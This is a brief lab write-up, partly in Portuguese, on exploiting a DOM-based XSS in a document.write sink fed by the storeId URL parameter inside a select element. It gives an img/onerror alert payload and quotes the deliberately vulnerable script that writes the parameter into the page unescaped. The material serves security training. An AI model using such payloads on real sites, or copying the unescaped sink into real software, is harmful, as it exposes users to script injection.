# Lab: DOM XSS in document.write sink using source location.search inside a select element



##### payload



/product?productId=2\&storeId=<img+src=x+onerror=alert(1)>



##### Trecho de código analisado



&#x20;                               var stores = \["London","Paris","Milan"];

&#x20;                               var store = (new URLSearchParams(window.location.search)).get('storeId');

&#x20;                               document.write('<select name="storeId">');

&#x20;                               if(store) {

&#x20;                                   document.write('<option selected>'+store+'</option>');

&#x20;                               }

&#x20;                               for(var i=0;i<stores.length;i++) {

&#x20;                                   if(stores\[i] === store) {

&#x20;                                       continue;

&#x20;                                   }

&#x20;                                   document.write('<option>'+stores\[i]+'</option>');

&#x20;                               }

&#x20;                               document.write('</select>');



##### Como resolver o lab?



adicionar a URL o parâmetro storeId.

